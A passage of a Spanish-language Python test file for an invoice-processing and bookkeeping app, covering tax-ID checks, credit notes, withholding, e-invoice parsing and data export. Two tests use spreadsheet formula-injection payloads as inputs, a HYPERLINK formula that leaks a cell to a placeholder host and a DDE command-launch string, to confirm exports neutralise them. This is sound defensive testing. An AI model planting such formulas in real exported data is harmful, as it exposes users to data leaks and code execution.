    suya = {"id": clave, "datos": {**BUENA, "emisor": "Portes Imaginarios SL", "numero_factura": "F-0013"}}
    codigo, r = pantalla.pedir("POST", "/api/aprobar", suya)
    assert codigo == 409 and [x["texto"] for x in r["avisos"]] == [duda] and pantalla.pedir("POST", "/api/aprobar", suya | {"con_avisos": True})[0] == 200
    assert estados(b)["0017.pdf"] == ("sola", [])
    # y si se aprobó mal, al corregirla no se compara con lo que ella misma decía, ni se pregunta otra vez por lo que ya se dio por bueno
    assert pantalla.pedir("POST", "/api/comprobar", suya)[1]["avisos"] == [] == pantalla.pedir("POST", "/api/comprobar", suya | {"datos": suya["datos"] | {"emisor": "Ejemplo SL"}})[1]["avisos"]
    assert [x["texto"] for x in pantalla.pedir("POST", "/api/comprobar", suya | {"datos": suya["datos"] | {"emisor": "Tercera Inventada SL"}})[1]["avisos"]] == [duda]


def test_el_nombre_de_siempre_se_pone_de_un_clic(b, junio, pantalla, tmp_path_factory):
    """Con el nombre de otra empresa, el de siempre está al lado de su casilla: un clic y se aprueba. No se pone solo, que el equivocado puede ser el NIF."""
    from tests.ventanas import ventanas

    pantalla.pedir("POST", "/api/aprobar", {"id": meter(b, "una"), "datos": BUENA})
    meter(b, "otra", {**BUENA, "emisor": "Portes Imaginarios SL", "numero_factura": "F-0013"}, TEXTO.replace("F-0012", "F-0013") + "\nTransporte: Portes Imaginarios SL")
    r = ventanas(tmp_path_factory.mktemp("v"), """
      const v = await ventana(donde), casilla = v.uno('[name="emisor"]'), antes = casilla.value, boton = v.boton('Ejemplo SL', casilla.parentNode);
      const sale = [antes, casilla.parentNode.textContent.includes('aquí pone otro nombre'), !!boton];
      await v.pulsa(boton);
      sale.push(casilla.value);
      await v.pulsa(v.boton('Aprobar'));
      return [...sale, v.avisos];
    """, donde=f"http://127.0.0.1:{pantalla.s.server_port}/")
    assert r == ["Portes Imaginarios SL", True, True, "Ejemplo SL", ["Aprobada: Ejemplo SL, 1.100,00 €."]]
    assert {x["fichero"]: (x["estado"], x["datos"]["emisor"]) for x in b.todas()} == {"una.pdf": ("aprobada", "Ejemplo SL"), "otra.pdf": ("aprobada", "Ejemplo SL")}


def test_el_nombre_de_un_proveedor_conocido_con_el_nif_de_otro(b, junio, pantalla, tmp_path_factory):
    """Al revés: el NIF del proveedor va solo en el logotipo, que no se lee, y el único escrito es el de quien la trae. Con su nombre bien leído pasaba sola, y al 347 iba con el NIF de otro."""
    from tests.ventanas import ventanas

    papel = TEXTO.replace(" NIF B12345674", "") + "\nTransporte: Portes Imaginarios SL NIF A00000018"
    otra = lambda n, nif, **mas: meter(b, n, {**BUENA, "nif_emisor": nif, "numero_factura": n, **mas}, papel.replace("F-0012", n))  # noqa: E731
    pantalla.pedir("POST", "/api/aprobar", {"id": meter(b, "una"), "datos": BUENA})
    otra("F-0013", "A00000018"), otra("F-0014", "B12345674"), otra("F-0015", "A00000018", emisor="Cuarta Inventada SL")
    duda = "de «Ejemplo SL» has aprobado facturas con otro NIF, el B12345674: mira cuál es el de esta"
    assert estados(b) == {"una.pdf": ("aprobada", []), "F-0013.pdf": ("revisar", [duda]), "F-0014.pdf": ("sola", []), "F-0015.pdf": ("sola", [])}
    r = ventanas(tmp_path_factory.mktemp("v"), """
      const v = await ventana(donde), casilla = v.uno('[name="nif_emisor"]'), antes = casilla.value;
      await v.pulsa(v.boton('B12345674', casilla.parentNode));
      return [antes, casilla.value, v.dice('aprobar')];
    """, donde=f"http://127.0.0.1:{pantalla.s.server_port}/")
    assert r == ["A00000018", "B12345674", "Aprobar"]
    # al aprobarla a mano con ese NIF también se dice y, si se da por bueno, se sabe que tiene los dos y no se pregunta más: ni por esos ni por un tercero (las tiendas de una cadena)
    esa = {"id": next(x["id"] for x in b.todas() if x["fichero"] == "F-0013.pdf"), "datos": {**BUENA, "nif_emisor": "A00000018", "numero_factura": "F-0013"}}
    codigo, r = pantalla.pedir("POST", "/api/aprobar", esa)
    assert codigo == 409 and r["avisos"] == [{"texto": duda, "campo": "nif_emisor"}] and pantalla.pedir("POST", "/api/aprobar", esa | {"con_avisos": True})[0] == 200
    meter(b, "tercera", {**BUENA, "nif_emisor": "B00000018", "numero_factura": "F-0016"}, TEXTO.replace("F-0012", "F-0016").replace("B12345674", "B00000018"))
    assert estados(b)["tercera.pdf"] == ("sola", [])


def test_un_proveedor_conocido_que_firma_de_otra_manera(b, junio, pantalla):
    """Quien tiene una tienda firma unas veces con el nombre de ella y otras con el suyo. No se pregunta si el de siempre no está en la factura, el leído va junto a su NIF y no sale en las
    facturas de nadie más; el del negocio con el de su rótulo, que también va a veces junto al NIF de quien la emite, sale en las de todos."""
    papel = "TALLER EJEMPLO\n{}\nNIF 00000018H{}\nFactura {} fecha 03/02/2026\nBase 1.000,00 IVA 10% 100,00\nTOTAL 1.100,00 €"
    def otra(numero, nombre, firma="", detras="", tienda="TALLER EJEMPLO"):
        d = {**BUENA, "emisor": nombre, "nif_emisor": "00000018H", "numero_factura": numero}
        return meter(b, numero, d, papel.replace("TALLER EJEMPLO", tienda).format(firma, detras, numero)), d
    clave, d = otra("F-0001", "Taller Ejemplo")
    assert pantalla.pedir("POST", "/api/aprobar", {"id": clave, "datos": d})[0] == 200
    otra("F-0002", "Ana Inventada Prueba", "ANA INVENTADA PRUEBA", tienda=""), otra("F-0003", "Ana Inventada Prueba", "ANA INVENTADA PRUEBA")
    otra("F-0004", "Ana Inventada Prueba", detras="\n\nEntrega: Ana Inventada Prueba", tienda=""), otra("F-0005", "La Cueva Inventada", "Nombre comercial: LA CUEVA INVENTADA", tienda="")
    duda = "con ese NIF has aprobado facturas de «Taller Ejemplo», y aquí pone otro nombre: mira de quién es"
    assert estados(b) == {"F-0001.pdf": ("aprobada", []), "F-0002.pdf": ("sola", []), "F-0003.pdf": ("revisar", [duda]), "F-0004.pdf": ("revisar", [duda]), "F-0005.pdf": ("sola", [])}
    # en cuanto se aprueba una de otro proveedor en la que también sale, ya se sabe que ese nombre no es del primero
    clave = meter(b, "otro proveedor", {**BUENA, "numero_factura": "F-0009"}, TEXTO.replace("F-0012", "F-0009") + "\nLa Cueva Inventada")
    assert pantalla.pedir("POST", "/api/aprobar", {"id": clave, "datos": {**BUENA, "numero_factura": "F-0009"}})[0] == 200
    assert estados(b)["F-0005.pdf"] == ("revisar", [duda]) and estados(b)["F-0002.pdf"] == ("sola", [])


def test_de_un_proveedor_conocido_tambien_se_mira_el_numero(b, junio, pantalla):
    """Con la forma de siempre, el número no se comparaba con el papel: una cifra mal leída, o el del albarán, pasaba sola. Solo se calla lo que ya se contestó en otra suya."""
    def otra(nombre, leido, papel):
        return meter(b, nombre, {**BUENA, "numero_factura": leido}, TEXTO.replace("F-0012", papel) + "\nAlbarán n.º AL-2447")
    pantalla.pedir("POST", "/api/aprobar", {"id": otra("primera", "2026/06297", "2026/06297"), "datos": {**BUENA, "numero_factura": "2026/06297"}})
    otra("bien", "2026/06298", "2026/06298"), otra("mal", "0026/06299", "2026/06299")
    assert estados(b)["bien.pdf"] == ("sola", []) and estados(b)["mal.pdf"] == ("revisar", ["el número está a medias: en la factura pone «2026/06299»"])
    # el que del número pone solo el final: la primera se pregunta y las demás no
    clave = otra("sin serie", "4512", "7.4512")
    assert estados(b)["sin serie.pdf"] == ("revisar", ["el número está a medias: en la factura pone «7.4512»"])
    pantalla.pedir("POST", "/api/aprobar", {"id": clave, "datos": {**BUENA, "numero_factura": "4512"}})
    otra("otra sin serie", "4513", "7.4513")
    assert estados(b)["otra sin serie.pdf"] == ("sola", [])


def test_el_recargo_no_es_una_base_exenta():
    """Si el modelo no lee el recargo de equivalencia, lo que falta para el total estaba impreso y se ponía de base exenta. En un abono, al revés:
    con el total mal leído salía una exenta en positivo."""
    from facturas.cuadrar import arreglar

    dos = {**BUENA, "iva": [{"tipo": 21, "base": 100, "cuota": 21}, {"tipo": 10, "base": 50, "cuota": 5}], "total": 181.9}
    t = "Base 100,00 IVA 21,00 Recargo 5,20\nBase 50,00 IVA 5,00 Recargo 0,70\nTOTAL 181,90"
    assert arreglar(dos, t)["recargo"] == 5.9 and arreglar(dos, t)["iva"] == dos["iva"]
    una = {**BUENA, "iva": [{"tipo": 21, "base": 100, "cuota": 21}], "total": 126.2}
    assert arreglar(una, "Base 100,00 21,00 5,20 TOTAL 126,20")["recargo"] == 5.2
    assert arreglar({**una, "total": 131}, "Base 100,00 21,00 Exento 10,00 TOTAL 131,00")["iva"][-1] == {"tipo": 0, "base": 10, "cuota": 0}
    abono = {**BUENA, "iva": [{"tipo": 21, "base": -100, "cuota": -21}], "total": -100}
    assert arreglar(abono, "Abono -100,00 -21,00 21,00 TOTAL -121,00") == abono


def test_una_factura_a_nombre_de_otro_no_pasa_sola(b, junio):
    """Una factura leída que va a nombre de otra empresa pasaba sola (la electrónica no). Solo con señal clara: el NIF de otro junto a
    «Cliente» y el del negocio en ninguna parte; el tique sin destinatario sigue pasando."""
    from facturas.comprobar import motivos

    cuerpo = "Factura F-0012 Fecha 03/02/2026\n{}\nBase 1.000,00 IVA 10% 100,00\nTOTAL 1.100,00 €"
    de_otro = "Ejemplo SL NIF B12345674\n" + cuerpo.format("Cliente: Otra Empresa SL\nCalle Inventada 3\nNIF B-00000018")
    assert motivos(BUENA, de_otro, YO) == ["está a nombre de otro: «B00000018»"]
    for bien in ("Cliente: Bar Inventado NIF 00.000.001-R", "FACTURA SIMPLIFICADA", "Cliente: Bar Inventado NIF 0O0000O1R"):  # mal leído por el OCR
        assert motivos(BUENA, "Ejemplo SL NIF B12345674\n" + cuerpo.format(bien), YO) == [], bien
    # con el NIF de alguien más (el transportista), la primera de ese proveedor la mira una persona: el modelo puede haber cogido el que no es
    portes = "Ejemplo SL NIF B12345674\n" + cuerpo.format("Cliente: Bar Inventado\nTransportista: Portes Inventados SL NIF B00000018\nNIF del cliente: 00000001R")
    varios = "en la factura hay más de un NIF: mira cuál es el de quien la emite"
    assert motivos(BUENA, portes, YO) == [varios] == motivos({**BUENA, "nif_emisor": "B00000018"}, portes, YO)
    meter(b, "con portes", BUENA, portes)
    assert estados(b) == {"con portes.pdf": ("revisar", [varios])}
    b.decidir(next(x["id"] for x in b.todas()), "aprobada", BUENA)
    meter(b, "con portes dos", {**BUENA, "numero_factura": "F-0013"}, portes.replace("F-0012", "F-0013"))
    assert estados(b)["con portes dos.pdf"] == ("sola", [])
    assert motivos(BUENA, de_otro, "") == []  # sin saber el NIF del negocio no se puede decir
    meter(b, "de otra empresa", {**BUENA, "numero_factura": "F-0014"}, de_otro.replace("F-0012", "F-0014"))
    assert estados(b)["de otra empresa.pdf"] == ("revisar", ["está a nombre de otro: «B00000018»"])


def test_un_abono_en_positivo_o_un_negativo_sin_explicar_no_pasan_solos(b, junio):
    """Una nota de abono o una factura rectificativa impresa en positivo pasaba sola como un gasto más (1.000 € de gasto y 100 € de IVA
    deducible de más); unos importes en negativo en una factura que no dice que devuelva nada, también."""
    from facturas.comprobar import campo, motivos

    def texto(titulo, pie="", signo=""):
        return (f"Ejemplo SL NIF B12345674\n{titulo} F-0012 Fecha 03/02/2026\nCliente: Bar Inventado NIF 00000001R\n"
                f"Base {signo}1.000,00 IVA 10% {signo}100,00\nTOTAL {signo}1.100,00 €\n{pie}")

    resta = {**BUENA, "iva": [{"tipo": 10, "base": -1000, "cuota": -100}], "total": -1100}
    for titulo, dice in (("FACTURA RECTIFICATIVA (ABONO)", "factura rectificativa"), ("Ejemplo SL            NOTA DE ABONO", "nota de abono"),
                         ("Tipo de documento: Factura de crédito", "factura de crédito"), ("ABONO Nº", "abono n.º")):
        aviso = f"dice «{dice}» y el total está en positivo: si es un abono, los importes van en negativo"
        assert motivos(BUENA, texto(titulo), YO) == [aviso] and campo(aviso) == "total", titulo
        assert motivos(resta, texto(titulo, signo="-"), YO) == [], titulo  # en negativo y diciéndolo: bien
    # una factura corriente que habla de abonar o de rectificativas en la letra pequeña sigue pasando
    for pie in ("TOTAL A ABONAR 1.100,00 €", "Forma de pago: abono en cuenta ES00 1111 2222 0033 3333 4444",
                "En caso de devolución se emitirá factura rectificativa en el plazo de un mes."):
        assert motivos(BUENA, texto("Factura", pie), YO) == [], pie
    assert motivos(resta, texto("Factura", signo="-"), YO) == ["el total está en negativo y la factura no dice que sea un abono"]
    assert motivos(resta, texto("Factura", "Devolución de género", signo="-"), YO) == []
    meter(b, "abono", BUENA, texto("FACTURA RECTIFICATIVA (ABONO)"))
    assert estados(b)["abono.pdf"][0] == "revisar"


# --- 7. Carpetas que no se abrían: una factura electrónica a medias, o una carpeta de una versión más nueva ---


def test_un_ubl_a_medias_no_deja_la_carpeta_sin_abrir(b):
    """Un UBL con un impuesto sin su importe (`TaxSubtotal` sin `TaxAmount`) daba un AttributeError que nadie atendía: ni «revisar», ni
    «leer», ni la puerta del programa abrían esa carpeta. Ahora la factura va a revisión, o queda como «no se pudo leer»."""
    from facturas import electronica
    from facturas.ejemplo import ACEITE, LUZ
    from facturas.lanzador import Lanzador

    cuota = '<cbc:TaxAmount currencyID="EUR">6.30</cbc:TaxAmount><cac:TaxCategory>'
    assert cuota in ACEITE
    (b.carpeta / "aceite.xml").write_text(ACEITE.replace(cuota, "<cac:TaxCategory>"))
    (b.carpeta / "luz.xml").write_text(LUZ)
    (b.carpeta / "vacia.xml").write_text(ACEITE.replace("<cac:LegalMonetaryTotal>", "<cac:LegalMonetaryTotal><cbc:Nada/></cac:LegalMonetaryTotal><cac:Otro>")
                                         .replace("</cac:LegalMonetaryTotal>", "</cac:Otro>", 1))
    assert b.meter_electronicas() == 3
    e = estados(b)
    assert e["luz.xml"] == ("sola", []) and e["aceite.xml"] == ("revisar", ["la cuota del 21 % no sale", "bases, IVA y retención no suman el total"])
    assert e["vacia.xml"][0] == "revisar"
    # lo que el lector no espera de un fichero de otro es «no se entiende», no un fallo del programa
    roto = ACEITE.encode().replace(b"<cac:AccountingSupplierParty>", b"<cac:AccountingSupplierParty><cac:Party><cac:PartyTaxScheme/></cac:Party></cac:AccountingSupplierParty><cac:Vieja>")
    try:
        electronica.leer(roto.replace(b"</cac:AccountingSupplierParty>", b"</cac:Vieja>", 1))
    except electronica.NoSeEntiende:
        pass
    abiertas = []
    puerta = Lanzador(b.carpeta.parent / "conf" / "despacho.json", abrir_pantalla=lambda x, *a: abiertas.append(x.carpeta) or 9001)
    assert puerta.abrir(b.carpeta) == "http://127.0.0.1:9001/resumen" and abiertas == [b.carpeta]


def test_un_ubl_sin_moneda_no_pierde_el_iva_y_un_abono_en_negativo_no_sale_en_positivo():
    """Sin `DocumentCurrencyCode` (no es obligatorio) todos los impuestos se tomaban por «de otra moneda» y la factura se quedaba sin
    IVA. Y un abono (tipo 381) escrito ya en negativo salía en positivo, como un gasto más."""
    from facturas.ejemplo import ACEITE
    from facturas.electronica import leer

    buena = leer(ACEITE.encode())[0]["leido"]
    moneda = "<cbc:DocumentCurrencyCode>EUR</cbc:DocumentCurrencyCode>"
    assert moneda in ACEITE and len(buena["iva"]) == 2 and buena["total"] > 0
    assert leer(ACEITE.replace(moneda, "").encode())[0]["leido"] == buena
    en_dolares = leer(ACEITE.replace(moneda, "").replace('currencyID="EUR"', 'currencyID="USD"').encode())[0]
    assert "los importes no están en euros: escribe el total en euros" in en_dolares["avisos"]
    import re

    tipo = re.search(r"<cbc:InvoiceTypeCode>(\d+)</cbc:InvoiceTypeCode>", ACEITE)
    abono = ACEITE.replace(tipo[0], "<cbc:InvoiceTypeCode>381</cbc:InvoiceTypeCode>")
    resta = {**buena, "iva": [{**l, "base": -l["base"], "cuota": -l["cuota"]} for l in buena["iva"]], "total": -buena["total"]}
    assert leer(abono.encode())[0]["leido"] == resta  # en positivo, como manda el formato: resta
    negativo = re.sub(r'(currencyID="EUR">)(\d)', r"\1-\2", abono)
    assert leer(negativo.encode())[0]["leido"] == resta  # ya en negativo: también resta (salía en positivo)


def test_la_puerta_dice_que_la_carpeta_es_de_una_version_mas_nueva(b):
    """Abrir desde la puerta una carpeta de una versión más nueva del programa daba «Fallo del programa» y lo apuntaba como fallo; la
    orden «revisar» sí lo decía. Ahora la puerta dice lo mismo que la orden."""
    import http.client
    import threading

    from facturas import fallos, lanzador
    from facturas.formato import FORMATO

    with closing(sqlite3.connect(b.datos / "facturas.db")) as db:
        db.execute(f"PRAGMA user_version = {FORMATO + 1}")
        db.commit()
    puerta = lanzador.Lanzador(b.carpeta.parent / "conf" / "despacho.json", abrir_pantalla=lambda *a: 9001)
    with pytest.raises(ValueError, match="versión más nueva del programa"):
        puerta.abrir(b.carpeta)
    s = lanzador.servidor(puerta, 0)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    try:
        h = http.client.HTTPConnection("127.0.0.1", s.server_port, timeout=60)
        h.request("POST", "/api/abrir", json.dumps({"carpeta": str(b.carpeta)}).encode(), {"X-Facturas": "1"})
        r = h.getresponse()
        assert r.status == 409 and "Actualiza el programa antes de abrirla" in json.loads(r.read())["error"]
    finally:
        s.shutdown()
        s.server_close()
    assert fallos.leer() == []


def test_un_pdf_que_cuelga_a_pdfdetach_se_lee_como_cualquier_otro(b, monkeypatch):
    """Si `pdfdetach` no acababa con un PDF (hay un minuto de espera), el fallo no se atendía y la carpeta no se abría."""
    import subprocess

    from facturas import electronica

    def colgado(orden, **k):
        raise subprocess.TimeoutExpired(orden, 60)

    monkeypatch.setattr(subprocess, "run", colgado)
    (b.carpeta / "raro.pdf").write_bytes(b"%PDF-1.4")
    assert electronica.dentro_del_pdf(b.carpeta / "raro.pdf") is None and b.meter_electronicas() == 0


# --- 12. Un abono con retención no cuadraba nunca ---


def test_la_retencion_no_es_su_tanto_por_ciento(junio):
    """«7» de «IRPF 7 %  -3,50 €»: los 3,50 que no salían se tomaban por una parte exenta y la factura pasaba sola, con 7 € retenidos y 3,50 de más en gastos."""
    from facturas.comprobar import motivos
    from facturas.cuadrar import arreglar

    texto = "Factura F-0012 fecha 03/02/2026 NIF B12345674\nCliente: Bar Inventado NIF 00000001R\nBase 49,95 IVA 21% 10,49\nIRPF 7 %  -3,50 €\nTOTAL 56,94 €"
    leida = {**BUENA, "iva": [{"tipo": 21, "base": 49.95, "cuota": 10.49}], "retencion": 7, "total": 56.94}
    d = arreglar(leida, texto)
    assert (d["retencion"], d["iva"]) == (3.5, leida["iva"]) and motivos(d, texto, YO) == []
    # y otra que, por casualidad, daba otra base: 71,42 + 15 = 71,42 × 1,21
    texto = texto.replace("49,95", "67,38").replace("10,49", "14,15").replace("IRPF 7 %  -3,50 €", "% Ret. 15,00   Retención 10,11").replace("56,94", "71,42")
    leida = {**BUENA, "iva": [{"tipo": 21, "base": 67.38, "cuota": 14.15}], "retencion": 15, "total": 71.42}
    assert arreglar(leida, texto) == {**leida, "retencion": 10.11}
    assert arreglar({**leida, "retencion": 10.11}, texto) == {**leida, "retencion": 10.11}
    # ni lo que se paga es la base, ni lo retenido la cuota: 222,50 y 22,25 son un 10 %, y la factura es del 21 con un suplido
    texto = "Factura F-0012 fecha 03/02/2026 NIF B12345674\nBase 148,30 IVA 21% 31,14\nSuplidos 65,31\nTotal factura 244,75\nRetención IRPF 15 % -22,25\nTotal a pagar 222,50"
    leida = {**BUENA, "iva": [{"tipo": 21, "base": 213.61, "cuota": 31.14}], "retencion": 22.25, "total": 222.5}
    assert arreglar(leida, texto) == leida and motivos(leida, texto, YO)


def test_un_abono_con_retencion_cuadra(b, junio):
    """En un abono lo retenido también se devuelve (−200 − 42 + 30 = −212), pero la retención se restaba siempre: «bases, IVA y
    retención no suman el total» en todos los abonos con retención, leídos, electrónicos o corregidos a mano (la suma salía −272)."""
    from facturas.bandeja import corregir
    from facturas.comprobar import cuentas, suma
    from facturas.cuadrar import cuadra

    abono = {"emisor": "Asesoría Inventada SL", "nif_emisor": "B12345674", "numero_factura": "R-0003", "fecha": "2026-02-03",
             "iva": [{"tipo": 21, "base": -200, "cuota": -42}], "recargo": 0, "retencion": -30, "total": -212}
    for escrita in (-30, 30):  # se escriba como se escriba
        assert cuentas({**abono, "retencion": escrita}) == [] and cuadra({**abono, "retencion": escrita}) and suma({**abono, "retencion": escrita}) == -212
    assert cuentas({**abono, "total": -272}) == ["bases, IVA y retención no suman el total"]  # lo que antes se daba por bueno
    normal = {**abono, "iva": [{"tipo": 21, "base": 200, "cuota": 42}], "retencion": 30, "total": 212}
    assert cuentas(normal) == [] and cuentas({**normal, "retencion": -30}) == [] and cuentas({**normal, "total": 272}) != []
    d, avisos, sale = corregir({**abono, "iva": [{"tipo": "21", "base": "-200", "cuota": "-42"}], "retencion": "30", "total": "-212"}, YO)
    assert avisos == [] and sale == -212
    texto = ("Asesoría Inventada SL NIF B12345674\nFACTURA RECTIFICATIVA R-0003 Fecha 03/02/2026\nCliente: Bar Inventado NIF 00000001R\n"
             "Base -200,00 IVA 21% -42,00 Retención IRPF 15% 30,00\nTOTAL -212,00 €")
    meter(b, "abono", abono, texto)
    assert estados(b) == {"abono.pdf": ("sola", [])}


# --- 14. El plazo de conservación no contaba lo presentado ni casi nada de lo escrito a mano ---


def test_el_plazo_cuenta_todo_lo_de_cada_año(b):
    """Una carpeta con sus cuatro trimestres dados por presentados y nada más no tenía plazo (se podía borrar), y un año con solo sus
    datos, módulos, renta, apertura, ajustes o 303 mensuales no lo alargaba: se podía borrar un año antes de tiempo."""
    from facturas.conservar import plazo, se_puede_borrar

    assert plazo(b)["hasta"] is None
    b.cierres = {2026: {1: {"facturas": [], "externo": True, "303": {"71": 100.0}, "130": {"19": 50.0}}}}
    assert plazo(b)["hasta"] == date(2032, 12, 31) and se_puede_borrar(b, date(2032, 12, 30))[0] is False
    for n, seccion in enumerate(({"datos": {"epigrafe": "673.2"}}, {"modulos": {"personal_no_asalariado": "1"}}, {"renta": {"comunidad": "09"}},
                                 {"apertura": [{"cuenta": "572", "debe": "3000", "haber": ""}]}, {"ajustes": [{"fecha": "2027-12-31", "cuenta": "694", "debe": "50"}]},
                                 {"caja": {"cobros": [{"fecha": "2027-03-01", "importe": "10"}]}}, {"memoria_final": "Texto de la memoria"})):
        otra = bandeja(b.carpeta.parent / f"otra{n}")
        otra.cierres = b.cierres
        otra.guardar_hoja(2027, {"version": 1, "ingresos": {}, "otros": {}, "tratos": {}, "datos": {}, **seccion})
        assert plazo(otra)["hasta"] == date(2033, 12, 31), seccion
    en_blanco = bandeja(b.carpeta.parent / "en-blanco")
    en_blanco.guardar_hoja(2027, {"version": 1, "ingresos": {"1": []}, "otros": {}, "tratos": {}, "datos": {"epigrafe": "", "pendiente": " "}, "apertura": [{"cuenta": ""}]})
    assert plazo(en_blanco)["hasta"] is None  # una hoja guardada sin nada escrito no es nada
    mensual = bandeja(b.carpeta.parent / "mensual")
    mensual.meses_303 = {2028: {"01": {"lineas": [], "303": {"71": 10.0}}}}
    assert plazo(mensual)["hasta"] == date(2034, 12, 31)
    # y lo que lleva fecha en la base, aunque no sean facturas ni banco: un presupuesto
    from facturas.presupuestos import Presupuestos

    con_presupuesto = bandeja(b.carpeta.parent / "presupuesto")
    Presupuestos(con_presupuesto).crear({"tipo": "F2", "lineas": [{"concepto": "Menú", "precio": "10", "tipo": 10}]}, hoy=date(2029, 5, 4))
    assert plazo(con_presupuesto)["hasta"] == date(2035, 12, 31)


# --- 18. Entregar los datos: un fichero con fecha de antes de 1980, y textos que una hoja de cálculo toma por fórmulas ---


def test_se_entrega_aunque_un_fichero_tenga_fecha_de_antes_de_1980(b):
    """Un ZIP no admite fechas de antes de 1980: con un fichero así en la carpeta (una foto de una cámara sin la hora puesta) entregar
    los datos fallaba con un ValueError sin atender (en la pantalla, «datos no válidos»), y no había manera de entregarlos."""
    import os

    from facturas.conservar import entregar

    meter(b, "factura")
    (b.carpeta / "foto.jpg").write_bytes(b"\xff\xd8\xff\xe0 una foto")
    os.utime(b.carpeta / "foto.jpg", (0, 0))  # 1 de enero de 1970
    z = b.carpeta.parent / "entrega.zip"
    assert entregar(b, z)["ficheros"] >= 3
    with zipfile.ZipFile(z) as x:
        assert x.testzip() is None and x.read("foto.jpg") == b"\xff\xd8\xff\xe0 una foto" and x.getinfo("foto.jpg").date_time[0] == 1980
    assert not z.with_name("entrega.zip.nuevo").exists()


def test_la_entrega_no_pisa_un_leeme_ni_una_carpeta_del_cliente(b):
    """El ZIP llevaba dos «LEEME.txt» y dos «tablas/…» si el cliente ya tenía los suyos: al abrirlo, uno pisaba al otro."""
    from facturas.conservar import entregar

    (b.carpeta / "LeeMe.TXT").write_text("lo del cliente")
    (b.carpeta / "tablas").mkdir()
    (b.carpeta / "tablas" / "facturas.csv").write_text("lo del cliente")
    r = entregar(b, b.carpeta.parent / "entrega.zip")
    with zipfile.ZipFile(r["fichero"]) as x:
        nombres = x.namelist()
        assert len(nombres) == len({n.lower() for n in nombres}) and x.read("LeeMe.TXT") == x.read("tablas/facturas.csv") == b"lo del cliente"
        assert "tablas de la base/facturas.csv" in nombres and "- tablas de la base/: cada tabla" in x.read("LEEME de la entrega.txt").decode()


def test_un_programa_colgado_no_para_la_lectura(tmp_path, monkeypatch):
    """Un PDF estropeado puede dejar colgado al que le saca el texto: se esperaba para siempre, y con él las demás facturas."""
    from facturas import texto

    monkeypatch.setattr(texto, "MAXIMO", 0.2)
    assert texto.orden("sleep", "20") == ""


def test_lo_que_empieza_por_igual_no_llega_como_formula_a_los_csv_de_la_entrega(b):
    """El concepto de un cargo del banco o el nombre que trae una factura, si empiezan por «=», «+», «-» o «@», llegaban tal cual a los
    CSV de la entrega («para abrirlos con cualquier programa»): una hoja de cálculo los calcula al abrirlos."""
    import csv

    from facturas.banco import Banco
    from facturas.conservar import _para_csv, entregar

    formula = '=HYPERLINK("http://ejemplo.invalid/?"&A1,"Ver justificante")'
    Banco(b).meter("e.csv", ("Fecha;Concepto;Importe\n05/02/2026;\"" + formula.replace('"', '""') + "\";-2,00\n06/02/2026;RECIBO LUZ;-30,00\n").encode())
    z = b.carpeta.parent / "entrega.zip"
    entregar(b, z)
    with zipfile.ZipFile(z) as x:
        filas = list(csv.DictReader(io.StringIO(x.read("tablas/movimientos.csv").decode("utf-8-sig")), delimiter=";"))
        assert "apóstrofo" in x.read("LEEME.txt").decode()
        with closing(sqlite3.connect(":memory:")) as db:  # la base va tal cual: nada se pierde
            db.deserialize(x.read(".facturas/facturas.db"))
            assert [r[0] for r in db.execute("SELECT texto FROM movimientos ORDER BY id")] == [formula, "RECIBO LUZ"]
    assert [(f["texto"], f["importe"]) for f in filas] == [("'" + formula, "-2.0"), ("RECIBO LUZ", "-30.0")]
    for texto in ("=1+1", "+34 600 000 000", "-2+3", "@SUM(A1)", "\t=1+1", "\r=1+1", "\n=1+1", "-", "+cmd|' /C calc'!A0"):
        assert _para_csv(texto) == "'" + texto
    for valor in ("-12,50", "+5", "-1.234,56", "-3", "Bar = Restaurante", "a@b.invalid", "", None, -2.5, 7):  # los números y lo demás, como estaban
        assert _para_csv(valor) == valor


def test_lo_que_empieza_por_igual_no_llega_como_formula_a_los_excel(b, junio):
    """El nombre y el número que trae la factura de un proveedor, si empiezan por «=», se guardaban como fórmulas en los libros
    registro (y en el diario y el resumen del año): al abrir el libro, Excel las calcula."""
    import openpyxl

    from facturas import cuentas, enlace, partidas, partidas_excel

    rara = {**BUENA, "emisor": '=HYPERLINK("http://ejemplo.invalid/"&A1,"Ejemplo SL")', "numero_factura": "=1+1"}
    b.decidir(meter(b, "rara", rara, TEXTO.replace("Factura F-0012", "Factura =1+1")), "aprobada", rara)
    _, hechos = cuentas.ficheros(b, 2026, 1)
    _, del_año = cuentas.ficheros_anual(b, 2026)
    diario = partidas_excel.excel(b.carpeta / "trimestres" / "diario.xlsx", partidas.llevar(b, 2026))
    para_otros = enlace.exportar(b, 2026, "excel")[0]
    libros = [f for f in {*hechos, del_año, diario, para_otros} if f.suffix == ".xlsx"]
    assert len(libros) >= 6  # el resumen, los dos libros registro, el del año, el diario y el de otros programas
    vistos = set()
    for f in libros:
        for ws in openpyxl.load_workbook(f).worksheets:  # sin data_only: lo que hay escrito en cada casilla
            for fila in ws.iter_rows():
                for c in fila:
                    assert c.data_type != "f", (f.name, ws.title, c.coordinate, c.value)
                    if isinstance(c.value, str) and c.value.startswith("="):
                        vistos.add(c.value)
    assert vistos >= {"=1+1", rara["emisor"]}  # siguen ahí, como texto
    # y lo que es para una persona se imprime a lo ancho de una hoja: el del año sacaba el resumen en tres páginas, cortado por la mitad
    de_hacienda = {f for f in hechos if f.name.startswith("2026")}
    for f in {*libros} - de_hacienda - {para_otros}:
        for ws in openpyxl.load_workbook(f).worksheets:
            donde, ancho = (f.name, ws.title), sum(ws.column_dimensions[c].width for c in ws.column_dimensions)
            assert ws.sheet_properties.pageSetUpPr.fitToPage and (ws.page_setup.fitToWidth, ws.page_setup.fitToHeight) == (1, 0), donde
            assert ancho < (200 if ws.page_setup.orientation == "landscape" else 140), (*donde, ancho)  # con más, la letra no se lee


# --- 6 y 13. Trimestres presentados con otro programa ---

J = """INFORMACIÓN DE LA PRESENTACIÓN DE LA DECLARACIÓN
                                     Modelo {m}
   NIF Presentador: 00000001R
                     Ejercicio ...   {a}                  Período ... {t}T
                                                    Número justificante: {m}000000000{t}
{casillas}
"""
CASILLAS = {"303": "  Total cuota deducible ..... 45      0,00\n  Resultado ..... 46     {r}\n  Resultado de la liquidación ... 71     {r}",
            "130": "  Pago fraccionado previo del trimestre ( 04 – 05 – 06 ) ... 07           {r}\n"
                   "  Resultado de la autoliquidación ( 17 – 18 ) ... 19        {r}"}


def justificante(modelo, año, t, resultado="0,00"):
    from facturas.presentados import de_texto

    return de_texto(J.format(m=modelo, a=año, t=t, casillas=CASILLAS[modelo].format(r=resultado)))


def libro_de_otro(f, *filas):
    import openpyxl

    wb = openpyxl.Workbook()
